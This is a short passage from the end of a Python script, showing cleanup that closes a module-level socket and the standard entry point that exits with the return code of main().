        sock = _sock
        _sock = None
        if sock is not None:
            sock.close()
    return code


if __name__ == "__main__":
    sys.exit(main())
